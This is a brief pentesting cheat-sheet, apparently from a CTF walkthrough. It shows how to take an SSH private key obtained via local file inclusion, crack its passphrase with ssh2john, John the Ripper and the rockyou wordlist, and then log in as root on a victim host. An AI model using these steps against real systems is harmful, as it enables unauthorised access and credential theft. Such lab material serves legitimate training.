Able to get public and/or private key via LFI

## Bruce force password using private key.
* ssh2john id_rsa.key
=> id_rsa.key:$ssh2$2d2d2d2d...

* ssh2john id_rsa.key > hash
* john hash --fork=25 -w=/usr/share/wordlists/rockyou.txt
* john --show hash
=> id_rsa.key:gustateamo

## If having private key, can login without password
We login with the private key, no password needed:
* **`ssh -i id_rsa.key root@victim_ip`** without password gustateamo

## Ref:
* https://3mrgnc3.ninja/2017/04/d0not5top-ctf-walkthrough-by-digip/